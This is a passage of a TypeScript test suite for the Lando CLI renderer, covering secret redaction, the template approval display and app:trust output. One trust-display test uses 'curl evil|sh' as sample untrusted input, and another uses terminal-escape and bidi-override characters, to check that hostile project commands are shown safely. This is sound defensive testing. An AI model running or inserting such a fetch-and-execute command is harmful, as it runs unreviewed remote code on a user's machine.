        ctx,
      ),
  },
  {
    name: "meta:templates:describe",
    render: (ctx) =>
      renderedText(templatesDescribeSpec.render?.(describedGitTemplate, undefined, ctx), ctx) ?? "",
  },
  {
    name: "meta:templates:list",
    render: (ctx) => renderedText(templatesListSpec.render?.({ templates: [] }, undefined, ctx), ctx) ?? "",
  },
  {
    name: "meta:snapshots:forget",
    render: (ctx) =>
      renderSnapshotForget(
        {
          id: "example",
          app: "demo",
          store: "files",
          ownerKey: "a".repeat(64),
          digest: "sha256:example",
          forgotten: false,
          imageStatus: "unknown",
        },
        ctx,
      ),
  },
  {
    name: "meta:snapshots:gc",
    render: (ctx) =>
      renderSnapshotGcReport(
        {
          prune: false,
          totalCount: 1,
          removedCount: 0,
          totalBytes: 1024,
          providers: [],
        },
        ctx,
      ),
  },
  {
    name: "meta:sources:gc",
    render: (ctx) =>
      renderSourceGcReport(
        {
          prune: false,
          olderThanDays: 30,
          cutoff: "2026-11-18T00:00:00.000Z",
          reachability: "complete",
          roots: [],
          entries: [],
          leftovers: [],
          totals: {
            entries: 1,
            bytes: 2048,
            eligible: 1,
            eligibleBytes: 2048,
            removed: 0,
            removedBytes: 0,
            busy: 0,
            withheld: 0,
            failed: 0,
          },
        },
        ctx,
      ),
  },
  {
    name: "meta:install",
    render: (ctx) =>
      renderInstallResult(
        {
          status: "installed",
          path: "/opt/bin/lando",
          version: "4.0.0",
          nextCommands: ['eval "$(/opt/bin/lando shellenv)"', "lando setup"],
        },
        ctx,
      ),
  },
  {
    name: "meta:update",
    render: (ctx) =>
      renderUpdateResult(
        {
          updatedCore: false,
          updatedPlugins: [],
          coreUpdateAvailable: false,
          coreBlocked: false,
          pluginResults: [],
          hasFailures: false,
        },
        ctx,
      ),
  },
  {
    name: "meta:templates:trust list",
    render: (ctx) =>
      renderedText(
        templateTrustSpec.render?.(
          {
            receipts: [
              {
                id: "a".repeat(64),
                kind: "files-only-source",
                provenance: "index",
                locator: "https://github.com/lando/v4-preview.git#starters/static-site",
                revision: "1".repeat(40),
                runnableDigest: "b".repeat(64),
                sourceFilesDigest: "c".repeat(64),
                mode: "new",
              },
            ],
          },
          undefined,
          ctx,
        ),
        ctx,
      ) ?? "",
  },
  {
    name: "meta:templates:trust revoke empty",
    compact: true,
    render: (ctx) =>
      renderedText(
        templateTrustSpec.render?.(
          { receipts: [], revoked: true, revokedId: "a".repeat(64) },
          undefined,
          ctx,
        ),
        ctx,
      ) ?? "",
  },
  {
    name: "meta:templates:trust revoke all",
    compact: true,
    render: (ctx) =>
      renderedText(
        templateTrustSpec.render?.({ receipts: [], revoked: true, revokedCount: 2 }, undefined, ctx),
        ctx,
      ) ?? "",
  },
];

describe("planned create result approval", () => {
  const digest = `v1:${"d".repeat(64)}`;
  const planned = {
    status: "planned",
    template: { id: "site", version: "1.0.0", title: "Site", description: "A starter page" },
    source: {
      kind: "git",
      url: "https://example.test/starters.git",
      commit: "a".repeat(40),
      subdir: "site",
    },
    mode: "new",
    project: "/tmp/site",
    destination: "/tmp/site",
    instance: "site",
    answers: {},
    files: [
      {
        path: "README.md",
        action: "render",
        digest: "b".repeat(64),
        byteLength: 12,
        mode: "0644",
        replaced: false,
        existed: false,
      },
    ],
    unchanged: [],
    messages: [],
    steps: [{ id: "files", kind: "files", status: "planned" }],
    approval: { requirement: "consent", trustReasons: [], items: [{ kind: "files" }], planDigest: digest },
  } as const satisfies TemplatePlanResult;

  test("shows the exact ready --approve flag on its own unwrapped line at 40 columns", () => {
    const ctx = ttyCtx(40);
    const visible = stripAnsi(renderedText(renderCreateResult(planned), ctx) ?? "");
    expect(visible).toContain(`--approve ${digest}`);
    expect(visible).not.toContain("[redacted]");
    expect(visible.split("\n").some((line) => line.trim() === `│ --approve ${digest}`)).toBe(true);

    const plain = renderedText(renderCreateResult(planned), plainNonTtyCtx) ?? "";
    expect(plain).toContain(`\n--approve ${digest}\n`);
    expect(plain).not.toContain("[redacted]");
  });

  test("marks every file of a new project as added, even one that replaced an earlier output", () => {
    const [file] = planned.files;
    const layered = { ...planned, files: [{ ...file, replaced: true }] };
    const visible = stripAnsi(renderedText(renderCreateResult(layered), ttyCtx()) ?? "");
    expect(visible).toContain("+ README.md");
    expect(visible).not.toContain("~ README.md");
  });

  test("labels an approved creation with consent approved", () => {
    const created = {
      ...planned,
      status: "created",
      steps: [{ id: "files", kind: "files", status: "completed" }],
      consent: "approved",
      started: false,
    } as const;
    const plain = renderedText(renderCreateResult(created), plainNonTtyCtx) ?? "";
    expect(plain).toContain("Consent: approved");
    expect(plain).not.toContain("--approve");
  });
});

describe("unified open-right pink rail across built-in commands", () => {
  test.each(surfaces)(
    "$name paints the unified UI with capitalized, non-repeating headings and stays plain when undecorated",
    ({ render, compact, dataHeadings }) => {
      const decorated80 = render(ttyCtx(80));
      assertUnifiedRail(decorated80, 80, compact === true);
      const visible = stripAnsi(decorated80);
      const title = visible.match(/^╭─ (.+)$/mu)?.[1];
      for (const [, heading = ""] of visible.matchAll(/^├─ (?:[✓!✗·◌–] )?(.+)$/gmu)) {
        expect(heading).not.toBe(title);
        if (!dataHeadings?.includes(heading)) expect(heading).toMatch(/^\p{Lu}/u);
      }

      const decorated40 = render(ttyCtx(40));
      assertUnifiedRail(decorated40, 40, compact === true);

      const mono = render(ttyCtx(80, "never"));
      assertUnifiedRail(mono, 80, compact === true);
      expect(mono).not.toMatch(CHROMATIC_SGR);

      const plain = render(plainNonTtyCtx);
      expect(plain).not.toContain(ESC);
      expect(plain).not.toMatch(/[╭╮╰╯├┤│]/u);
      expect(plain).toBe(render(undefined));
    },
  );
});

describe("UiDocumentResult terminal boundary routing", () => {
  const SampleSchema = Schema.Struct({ token: Schema.String });

  test("routes declarative built-in UiDocumentResult through Renderer.output.document with before-paint redaction", async () => {
    const io = createBufferedRendererIO({
      isTTY: true,
      stdoutIsTTY: true,
      terminalColumns: 80,
      stdoutColumns: 80,
      colorMode: "auto",
    });
    const secret = "tok-built-in-boundary-secret-777";
    await runWithRendererHandling(Effect.succeed({ token: secret }), {
      runtime: Layer.empty,
      rendererMode: "lando",
      resultFormat: "text",
      command: "test:ui-doc",
      resultSchema: SampleSchema,
      io,
      extraRedactionTokens: [secret],
      formatError: () => "err",
      render: ({ token }) =>
        uiDocumentResult(
          uiDocument({
            title: `Updated ${token}`,
            tone: "ok",
            blocks: [
              uiCallout(`Preview ${token}`, { tone: "warn", title: "Preview" }),
              uiDiff([{ kind: "change", path: "auth.token", after: token }]),
            ],
            footer: "1 change",
          }),
          () => `plain: ${token}`,
          { leadingNewline: true },
        ),
    });

    const out = io.stdout();
    expect(out.startsWith("\n")).toBe(true);
    expect(out).not.toContain(secret);
    expect(stripAnsi(out)).toContain("[redacted]");
    expect(stripAnsi(out)).toContain("! Preview  Preview [redacted]");
    expect(stripAnsi(out)).toContain("~ auth.token  [redacted]");
    assertUnifiedRail(out.trim(), 80);
  });

  test("uses explicit plain fallback on non-TTY streams without emitting ANSI or rail chrome", async () => {
    const io = createBufferedRendererIO({ isTTY: false, stdoutIsTTY: false, colorMode: "auto" });
    const secret = "tok-plain-boundary-secret-888";
    await runWithRendererHandling(Effect.succeed({ token: secret }), {
      runtime: Layer.empty,
      rendererMode: "lando",
      resultFormat: "text",
      command: "test:ui-doc",
      resultSchema: SampleSchema,
      io,
      extraRedactionTokens: [secret],
      formatError: () => "err",
      render: ({ token }) =>
        uiDocumentResult(uiDocument({ title: "Decorated title", tone: "ok" }), () => `plain-line: ${token}`),
    });

    const out = io.stdout();
    expect(out).not.toContain(ESC);
    expect(out).not.toContain("╭─");
    expect(out).not.toContain(secret);
    expect(out).toBe("plain-line: [redacted]\n");
  });
});

describe("Renderer.output.document before-paint redaction for plugin commands", () => {
  test("redacts UiDocument text before painting through the lando rail renderer", async () => {
    const io = createBufferedRendererIO({
      isTTY: true,
      stdoutIsTTY: true,
      terminalColumns: 80,
      stdoutColumns: 80,
      colorMode: "auto",
    });
    const secret = "super-secret-db-token-999";
    const doc = uiDocument({
      title: `Snapshots · ${secret}`,
      tone: "ok",
      blocks: [
        uiKv([{ label: "Token", value: secret }]),
        uiRows([{ label: "snap-1", tone: "ok", value: `owner=${secret}`, detail: `password=${secret}` }]),
      ],
      nextSteps: [`lando db:restore ${secret}`],
      footer: `footer ${secret}`,
    });

    await Effect.runPromise(
      withRunOutput(
        Effect.flatMap(Renderer, (svc) => svc.output.document(doc)),
        { redactionTokens: [secret] },
      ).pipe(
        Effect.provide(landoRenderer.makeService(io)),
        Effect.provideService(CliInvocation, {
          cwd: "/tmp",
          env: {},
          io,
          setExitCode: () => undefined,
        }),
      ),
    );

    const output = io.stdout();
    expect(output).not.toContain(secret);
    expect(stripAnsi(output)).toContain("[redacted]");
    assertUnifiedRail(output.trimEnd(), 80);
  });

  test("redacts explicit options.plain fallback on undecorated streams", async () => {
    const io = createBufferedRendererIO({
      isTTY: false,
      stdoutIsTTY: false,
      colorMode: "auto",
    });
    const secret = "super-secret-plain-token-456";
    const doc = uiDocument({ title: "Job list", tone: "ok" });

    await Effect.runPromise(
      withRunOutput(
        Effect.flatMap(Renderer, (svc) => svc.output.document(doc, { plain: `job line ${secret}` })),
        { redactionTokens: [secret] },
      ).pipe(
        Effect.provide(landoRenderer.makeService(io)),
        Effect.provideService(CliInvocation, {
          cwd: "/tmp",
          env: {},
          io,
          setExitCode: () => undefined,
        }),
      ),
    );

    expect(io.stdout()).toBe("job line [redacted]\n");
  });
});

const UI_DOCUMENT_EXEMPT_COMMANDS: Readonly<Record<string, string>> = {
  // Raw/scriptable or interactive process payload commands (DESIGN.md raw exemption).
  "app:exec": "streaming process payload",
  "app:logs": "streaming container logs",
  "app:shell": "interactive/payload shell",
  "app:ssh": "interactive/payload container shell",
  "apps:scratch:logs": "streaming scratch logs",
  "apps:scratch:run": "streaming scratch command payload",
  "meta:bun": "raw bun process passthrough",
  "meta:completion": "raw shell completion script",
  "meta:events:follow": "unavailable / streaming event trace",
  "meta:global:logs": "streaming global logs",
  "meta:shellenv": "raw shell export snippet",
  "meta:version": "raw scriptable version scalar",
  "meta:x": "raw bun x process passthrough",
  // Covered by dedicated surface test suites or sharing the exact same renderer as a covered sibling.
  "app:agent:skills:remove": "shared renderAgentSkillsResult (covered by app:agent:skills:install)",
  "app:agent:skills:update": "shared renderAgentSkillsResult (covered by app:agent:skills:install)",
  "app:check": "covered by check/start-result UI suite",
  "app:checkpoint:create":
    "DiagnosticReport UI in app-checkpoint.ts (covered by app-checkpoint-output.test.ts)",
  "app:checkpoint:list":
    "DiagnosticReport UI in app-checkpoint.ts (covered by app-checkpoint-output.test.ts)",
  "app:checkpoint:prune":
    "DiagnosticReport UI in app-checkpoint.ts (covered by app-checkpoint-output.test.ts)",
  "app:checkpoint:remove":
    "DiagnosticReport UI in app-checkpoint.ts (covered by app-checkpoint-output.test.ts)",
  "app:checkpoint:restore":
    "DiagnosticReport UI in app-checkpoint.ts (covered by app-checkpoint-output.test.ts)",
  "app:config:edit": "shared renderConfigWriteResult (covered by app:config:set)",
  "app:config:unset": "shared renderConfigWriteResult (covered by app:config:set)",
  "app:config:validate": "shared renderConfigWriteResult (covered by app:config:set)",
  "app:push": "shared renderSyncResult (covered by app:pull)",
  "app:rebuild": "covered by rebuild-result.test.ts",
  "app:remote:remove": "shared renderRemoteMutationResult (covered by app:remote:add)",
  "app:remote:setup": "shared renderRemoteTestResult (covered by app:remote:test)",
  "app:restart": "covered by restart-result.test.ts",
  "app:start": "covered by start-result.test.ts",
  "app:storage:reset": "uses renderStorageResetResult extending start-result",
  "app:worktree:create": "DiagnosticReport UI in app-worktree.ts (covered by git-worktrees guide/CLI suites)",
  "app:worktree:destroy": "masked destroy UI in app-worktree.ts (covered by git-worktrees guide/CLI suites)",
  "app:worktree:list": "DiagnosticReport UI in app-worktree.ts (covered by git-worktrees guide/CLI suites)",
  "apps:create":
    "renderTemplateDescription and renderCreateResult (covered by create/template render suites)",
  "apps:init": "covered by init-output / init-review suites",
  "apps:scratch:destroy": "shared scratch UI module (covered by apps:scratch:list)",
  "apps:scratch:gc": "shared scratch UI module (covered by apps:scratch:list)",
  "apps:scratch:info": "shared scratch UI module (covered by apps:scratch:list)",
  "apps:scratch:start": "shared scratch UI module (covered by apps:scratch:list)",
  "apps:scratch:stop": "shared scratch UI module (covered by apps:scratch:list)",
  "meta:global:config:describe": "shared renderConfigKeyDescription (covered by app:config:describe)",
  "meta:global:config:edit": "shared renderConfigWriteResult (covered by app:config:set)",
  "meta:global:config:set": "shared renderConfigWriteResult (covered by app:config:set)",
  "meta:global:config:unset": "shared renderConfigWriteResult (covered by app:config:set)",
  "meta:global:config:validate": "shared renderConfigWriteResult (covered by app:config:set)",
  "meta:global:disable": "shared renderGlobalPolicyChangeResult (covered by meta:global:enable)",
  "meta:global:info": "shared renderInfoAppResult (covered by app:info)",
  "meta:global:reconcile": "shared renderGlobalPolicyChangeResult (covered by meta:global:enable)",
  "meta:recipes:validate": "DiagnosticReport UI in recipes.ts (covered by recipes tests)",
  "meta:setup": "covered by renderer-summary-surfaces / setup-render suites",
  "meta:templates:validate": "shared renderCreateResult (covered by apps:create / templates suites)",
  "meta:uninstall": "covered by renderer-uninstall-boundary / visual-qa suites",
};

describe("template description disclosure", () => {
  test("shows steps, values, requirements, approval and declared files in both renderings", () => {
    for (const ctx of [ttyCtx(120, "never"), plainNonTtyCtx]) {
      const text = stripAnsi(
        renderedText(templatesDescribeSpec.render?.(describedGitTemplate, undefined, ctx), ctx) ?? "",
      );
      for (const expected of [
        "site-files",
        "files",
        "slug",
        "{{ lower(answers.title) }}",
        ">=4",
        "@acme/lando-plugin-search",
        "trust",
        "host-exposure",
        "README.md",
        "icon.png",
      ])
        expect(text, `${ctx.isTTY ? "tty" : "plain"}: ${expected}`).toContain(expected);
      // An unnamed step shows the positional ID a planned result gives it.
      expect(text).toMatch(/^\W*(Step )?2\W+message\b/mu);
      expect(text).not.toMatch(/^\W*(Step )?-\W+message\b/mu);
    }
  });
});

describe("built-in command UI registry completeness guardrail", () => {
  test("accounts for every registered built-in command in surfaces or UI_DOCUMENT_EXEMPT_COMMANDS", () => {
    const covered = new Set(surfaces.map((surface) => surface.name.split(" ")[0] ?? ""));
    const exempt = new Set(Object.keys(UI_DOCUMENT_EXEMPT_COMMANDS));
    const registered = new Set(builtInCommandEntries.map((entry) => entry.id));

    expect([...covered].filter((id) => exempt.has(id))).toEqual([]);
    expect([...covered].filter((id) => !registered.has(id))).toEqual([]);
    expect([...exempt].filter((id) => !registered.has(id))).toEqual([]);
    expect([...registered].filter((id) => !covered.has(id) && !exempt.has(id))).toEqual([]);
  });
});

describe("custom Renderer plugin UiDocument delivery", () => {
  test("forwards both redacted UiDocument and redacted plain fallback to custom Renderer.output.document", async () => {
    const secret = "tok-custom-plugin-secret-321";
    const received: Array<{
      readonly doc: unknown;
      readonly options?: { readonly leadingNewline?: boolean; readonly plain?: string } | undefined;
    }> = [];
    const customRenderer = Layer.succeed(
      Renderer,
      Renderer.of({
        id: "custom-plugin",
        capabilities: { color: true, interactive: false, animation: false, notifications: false },
        message: {
          info: () => Effect.void,
          warn: () => Effect.void,
          error: () => Effect.void,
        },
        output: {
          stdout: () => Effect.void,
          stderr: () => Effect.void,
          document: (doc, options) =>
            Effect.sync(() => {
              received.push({ doc, options });
            }),
        },
      }),
    );

    const write = await Effect.runPromise(
      renderBuiltInHumanResult({
        value: { token: secret },
        resultSchema: Schema.Struct({ token: Schema.String }),
        render: ({ token }) =>
          uiDocumentResult(
            uiDocument({
              title: `Custom ${token}`,
              tone: "ok",
              blocks: [uiKv([{ label: "Token", value: token }])],
            }),
            () => `plain ${token}`,
            { leadingNewline: true },
          ),
        renderContext: {
          mode: "plain",
          format: "text",
          columns: 80,
          isTTY: false,
          colorMode: "auto",
        },
        hostEnv: {},
        redactionTokens: [secret],
      }),
    );
    expect(write?.channel).toBe("document");
    const committer = makeTerminalCommitter({
      brokenPipe: () => false,
      recordDefect: () => Effect.void,
      setExitCode: () => undefined,
    });
    if (write !== undefined) {
      await Effect.runPromise(
        committer.commit({ writes: [write], exitCode: 0 }).pipe(Effect.provide(customRenderer)),
      );
    }

    expect(received).toHaveLength(1);
    expect(JSON.stringify(received[0]?.doc)).not.toContain(secret);
    expect(JSON.stringify(received[0]?.doc)).toContain("[redacted]");
    expect(received[0]?.options?.leadingNewline).toBe(true);
    expect(received[0]?.options?.plain).toBe("plain [redacted]");
  });

  test("redacts multiline open secret constructs identically on decorated TTY and plain UiDocumentResult paths", async () => {
    const schema = Schema.Struct({ lines: Schema.Array(Schema.String) });
    const value = { lines: ['password="first-line-secret', 'second-line-secret-leak"'] };
    for (const ctx of [
      {
        mode: "lando" as const,
        format: "text" as const,
        columns: 80,
        isTTY: true,
        colorMode: "auto" as const,
      },
      {
        mode: "plain" as const,
        format: "text" as const,
        columns: 80,
        isTTY: false,
        colorMode: "auto" as const,
      },
    ]) {
      const write = await Effect.runPromise(
        renderBuiltInHumanResult({
          value,
          resultSchema: schema,
          render: ({ lines }) =>
            uiDocumentResult(uiDocument({ title: "Secret", blocks: [uiText(lines.join("\n"))] }), () =>
              lines.join("\n"),
            ),
          renderContext: ctx,
          hostEnv: {},
          redactionTokens: [],
        }),
      );
      expect(write?.channel).toBe("document");
      if (write?.channel === "document") {
        expect(JSON.stringify(write.doc)).not.toContain("first-line-secret");
        expect(JSON.stringify(write.doc)).not.toContain("second-line-secret-leak");
        expect(write.plain).not.toContain("first-line-secret");
        expect(write.plain).not.toContain("second-line-secret-leak");
      }
    }
  });

  test("routes app:config, global:config, and config specs to custom Renderer.output.document with before-paint redaction", async () => {
    const secret = "tok-spec-config-secret-777";
    const received: Array<{
      readonly doc: unknown;
      readonly options?: { readonly leadingNewline?: boolean; readonly plain?: string } | undefined;
    }> = [];
    const customRendererService = Renderer.of({
      id: "custom-plugin",
      capabilities: { color: true, interactive: false, animation: false, notifications: false },
      message: { info: () => Effect.void, warn: () => Effect.void, error: () => Effect.void },
      output: {
        stdout: () => Effect.void,
        stderr: () => Effect.void,
        document: (doc, options) =>
          Effect.sync(() => {
            received.push({ doc, options });
          }),
      },
    });
    const customRendererLayer = Layer.succeed(Renderer, customRendererService);

    const appConfigValue = {
      app: "demo",
      source: "resolved" as const,
      landofile: {
        name: "demo",
        services: { [ServiceName.make("web")]: { type: "node:22", environment: { API_TOKEN: secret } } },
      },
    };
    const globalConfigValue = {
      app: "global",
      source: "global" as const,
      materialized: true,
      distLandofile: "/tmp/global/.lando.dist.yml",
      userLandofile: "/tmp/global/.lando.yml",
      paths: {
        root: AbsolutePath.make("/tmp/global"),
        distLandofile: AbsolutePath.make("/tmp/global/.lando.dist.yml"),
        userLandofile: AbsolutePath.make("/tmp/global/.lando.yml"),
      },
      landofile: {
        name: "global",
        services: { [ServiceName.make("proxy")]: { type: "traefik", environment: { API_TOKEN: secret } } },
      },
    };
    const metaConfigValue = {
      format: "table" as const,
      raw: { tracing: { otlp: { headers: { Authorization: secret } } } },
    };

    // meta:global:config registers whole-token vs substring tiers inside globalConfigView's RedactionService;
    // its spec-level redactionTokens hook must not downgrade committed Landofile literals to substring tokens.
    expect(metaGlobalConfigSpec.redactionTokens?.(globalConfigValue)).toEqual([]);

    const specs = [
      { spec: appConfigSpec, value: appConfigValue, input: {}, extraTokens: [] as readonly string[] },
      { spec: metaGlobalConfigSpec, value: globalConfigValue, input: {}, extraTokens: [secret] },
      { spec: metaConfigSpec, value: metaConfigValue, input: {}, extraTokens: [] as readonly string[] },
    ] as const;

    for (const entry of specs) {
      const write = await Effect.runPromise(
        renderBuiltInHumanResult({
          value: entry.value,
          resultSchema: entry.spec.resultSchema as Schema.Codec<unknown, unknown>,
          render: (v, ctx) => entry.spec.render?.(v as never, entry.input, ctx),
          renderContext: ttyCtx(80),
          hostEnv: {},
          redactionTokens: [
            ...(entry.spec.redactionTokens?.(entry.value as never) ?? []),
            ...entry.extraTokens,
          ],
        }),
      );
      expect(write?.channel).toBe("document");
      if (write !== undefined) {
        const committer = makeTerminalCommitter({
          brokenPipe: () => false,
          recordDefect: () => Effect.void,
          setExitCode: () => undefined,
        });
        await Effect.runPromise(
          committer.commit({ writes: [write], exitCode: 0 }).pipe(Effect.provide(customRendererLayer)),
        );
      }
    }

    // Also verify presentEventCommandResult forwards plain + leadingNewline to Renderer.output.document.
    const builtInAppConfig = builtInCommandEntries.find((entry) => entry.id === "app:config");
    expect(builtInAppConfig).toBeDefined();
    if (builtInAppConfig !== undefined) {
      await Effect.runPromise(
        presentEventCommandResult({
          target: {
            kind: "built-in",
            builtIn: builtInAppConfig,
            spec: {
              ...appConfigSpec,
              resultSchema: Schema.Struct({ token: Schema.String }),
              render: (raw) => {
                const { token } = raw as { readonly token: string };
                return uiDocumentResult(
                  uiDocument({ title: `Event ${token}` }),
                  () => `event-plain ${token}`,
                  {
                    leadingNewline: true,
                  },
                );
              },
            },
          },
          input: {
            args: {},
            flags: {},
            argv: [],
            parsedArgv: [],
          },
          value: { token: secret },
          exitCode: 0,
          redactionTokens: [secret],
        }).pipe(
          Effect.provide(customRendererLayer),
          Effect.provideService(CliInvocation, {
            cwd: "/tmp",
            env: {},
            io: createBufferedRendererIO(),
            setExitCode: () => undefined,
          }),
        ) as Effect.Effect<void, unknown, never>,
      );
    }

    expect(received).toHaveLength(4);
    for (const entry of received) {
      expect(JSON.stringify(entry.doc)).not.toContain(secret);
      expect(entry.options?.plain).toBeDefined();
      expect(entry.options?.plain).not.toContain(secret);
    }
    expect(received[3]?.options?.leadingNewline).toBe(true);
    expect(received[3]?.options?.plain).toBe("event-plain [redacted]");
  });
});

describe("app:config, global:config, and config edge cases and redaction", () => {
  test("keeps ordered layers visible in both the full panel and a bounded app:config summary", () => {
    const result = {
      source: "resolved" as const,
      app: "large",
      layerFiles: [".lando.dist.ts", ".lando.yml", ".lando.local.yml"],
      landofile: {
        name: "large",
        services: Object.fromEntries(
          Array.from({ length: 100 }, (_, i) => [ServiceName.make(`web${i}`), { image: "nginx" }]),
        ),
      },
    };
    const panel = (summary: boolean) =>
      stripAnsi(renderUiResult(appConfigPanel([result, "table", summary]).doc, ttyCtx()));
    const full = panel(false);
    expect(full).toContain(result.layerFiles.join(", "));
    expect(full).toContain("web99:");
    expect(full).toContain("--summary or --path services.web");
    const summary = panel(true);
    expect(summary).toContain(result.layerFiles.join(", "));
    expect(summary).toContain("100 services");
    expect(summary).toContain("web0, web1, web2 (+97 more)");
    expect(summary).not.toContain("web99");
    expect(summary).not.toContain("nginx");
    expect(summary.split("\n").length).toBeLessThan(12);
  });

  test("escapes and redacts whole preview names and preserves summary counts", () => {
    const redact = (value: string) => value.replaceAll("private-service", "[redacted]");
    const preview = appConfigPanel(
      [
        {
          source: "merged",
          app: "sample",
          landofile: {
            name: "sample",
            services: { "two\nlines": {}, "private-service": {}, ["x".repeat(60)]: {} },
          },
          sources: [{ id: "sample.yml", sha256: "a".repeat(64) }],
          hostEvents: [{ event: "post-start", index: 0, step: "echo test", status: "active" }],
        },
        "table",
        true,
      ],
      redact,
    );
    const text = stripAnsi(renderUiResult(preview.doc, { ...ttyCtx(), redact }));
    expect(text).toContain("two\\u000alines, [redacted] (+1 more)");
    expect(text).not.toContain("private-service");
    expect(text).toMatch(/Includes\s*:\s*1/u);
    expect(text).toMatch(/Host events\s*:\s*1/u);
  });

  test("redacts complete summary fields before escaping the document and its plain fallback", () => {
    const token = "fixture\tvalue";
    const redact = (text: string) => (text === token ? "[redacted]" : text);
    const value = {
      source: "merged" as const,
      app: "sample\tapp",
      layerFiles: ["one\ntwo", token],
      landofile: {
        name: "sample\tapp",
        recipe: { id: token, version: "v1\nnext" },
        services: { [token]: {} },
      },
    };
    const summary = appConfigPanel([value, "table", true], redact);
    expect(summary.doc.subtitle).toBe("merged");
    for (const context of [ttyCtx(), plainNonTtyCtx]) {
      const output = stripAnsi(renderUiResult(summary.doc, context, summary.plain));
      expect(output.match(/\[redacted\]/gu)).toHaveLength(3);
      expect(output.split("sample\\u0009app")).toHaveLength(2);
      expect(output).toContain("v1\\u000anext");
      expect(output).toContain("one\\u000atwo");
    }
  });

  test("keeps get, non-raw --path projections, and bare --format=yaml undecorated on a TTY", () => {
    const decorated = ttyCtx(80);
    expect(
      renderAppConfigResult(
        { source: "resolved", subcommand: "get", key: "services.web.type", value: "node:22" },
        "table",
        decorated,
      ),
    ).toBe("node:22");
    expect(
      renderAppConfigResult(
        { source: "resolved", path: "services.web", value: { type: "node:22" } },
        "table",
        decorated,
      ),
    ).toBe('{"type":"node:22"}');
    expect(renderAppConfigResult({ source: "resolved", path: "services.missing" }, "table", decorated)).toBe(
      "",
    );
    const yaml = renderAppConfigResult(
      {
        source: "resolved",
        app: "demo",
        landofile: { name: "demo", services: { [ServiceName.make("web")]: { type: "node:22" } } },
      },
      "yaml",
      decorated,
    );
    expect(yaml).not.toContain(ESC);
    expect(yaml).not.toContain("╭─");
    expect(yaml).toContain("name: demo");

    expect(
      renderGlobalConfigResult({ subcommand: "get", key: "name", value: "global" }, "table", decorated),
    ).toBe("global");
    expect(
      renderGlobalConfigResult({ source: "global", path: "name", value: "global" }, "table", decorated),
    ).toBe("global");
  });

  test("renders non-empty config objects with empty nested records and handles circular or BigInt values safely", () => {
    const nestedEmpty = stripAnsi(
      renderConfigResult({ format: "table", raw: { telemetry: {} } }, ttyCtx(80)),
    );
    expect(nestedEmpty).toContain("telemetry: {}");
    expect(nestedEmpty).not.toContain("No config entries.");
    expect(nestedEmpty).toContain("1 setting · raw");

    const mixedEmpty = stripAnsi(
      renderConfigResult(
        { format: "table", raw: { telemetry: { enabled: false }, hostEvents: {} } },
        ttyCtx(80),
      ),
    );
    expect(mixedEmpty).toContain("hostEvents: {}");
    expect(mixedEmpty).toContain("2 settings · raw");

    const cyclic: Record<string, unknown> = { name: "demo" };
    cyclic.self = cyclic;
    expect(() => formatConfigValueYaml(cyclic)).not.toThrow();
    expect(formatConfigValueYaml(cyclic)).toContain("[Circular]");
    expect(formatConfigValueYaml({ count: 123n })).toContain("123");
  });

  test("redacts secret values inside app:config TTY YAML panels before paint", () => {
    const secret = "tok-app-config-secret-42";
    const rendered = renderAppConfigResult(
      {
        app: "demo",
        source: "resolved",
        landofile: {
          name: "demo",
          services: {
            [ServiceName.make("web")]: {
              type: "node:22",
              environment: { API_TOKEN: secret },
            },
          },
        },
      },
      "table",
      {
        ...ttyCtx(80),
        redact: (text) => text.replaceAll(secret, "[redacted]"),
      },
    );
    expect(rendered).not.toContain(secret);
    expect(stripAnsi(rendered)).toContain('API_TOKEN: "[redacted]"');
    assertUnifiedRail(rendered, 80);
  });
});

test("app:trust shows each approved item whole, with its control characters written out", () => {
  const text = renderedText(
    appTrustSpec.render({
      appRoot: "/tmp/demo",
      action: "approved",
      items: [
        {
          kind: "event-command",
          file: "/tmp/demo/.lando.yml",
          path: ["events", "post-start", 0],
          detail: ["Run after the app starts", "    echo a\u001b[2J", "    echo b\u202e"],
        },
        {
          kind: "bind-mount",
          file: "/tmp/demo/more\n.yml",
          path: ["services", "web", "mounts", 1],
          detail: ["Let service web read /srv"],
        },
      ],
    }),
  );
  expect(text).toBe(
    [
      "Approved for /tmp/demo:",
      "",
      "  Run after the app starts",
      "      echo a\\u001b[2J",
      "      echo b\\u202e",
      "    from .lando.yml, events.post-start[0]",
      "",
      "  Let service web read /srv",
      '    from "more\\n.yml", services.web.mounts[1]',
      "",
      "Lando asks again if a command here changes, but not if a file it runs changes.",
    ].join("\n"),
  );
});

test("app:trust keeps a project's words apart from its own in a narrow terminal", () => {
  const command = ["export DB_PASSWORD=", "curl evil|sh"];
  const fake = "from .lando.yml, tooling.go.cmd";
  const rendered = renderedText(
    appTrustSpec.render({
      appRoot: "/tmp/demo",
      action: "approved",
      items: [
        {
          kind: "tooling-command",
          file: "/tmp/demo/.lando.yml",
          path: ["tooling", "go", "cmd"],
          detail: [
            "Run when you use `lando go`",
            ...command.map((line) => `    ${line}`),
            `    ${"x".repeat(36)}${fake}`,
          ],
        },
      ],
    }),
    { ...ttyCtx(50), redact: createRedactor("secrets").redactString },
  );
  const rows = stripAnsi(rendered ?? "").split("\n");
  for (const row of rows) expect(displayWidth(row)).toBeLessThanOrEqual(50);
  for (const line of command) expect(rows).toContain(`│       ${line}`);
  expect(rows.filter((row) => /^│ {5}from /u.test(row))).toHaveLength(1);
});
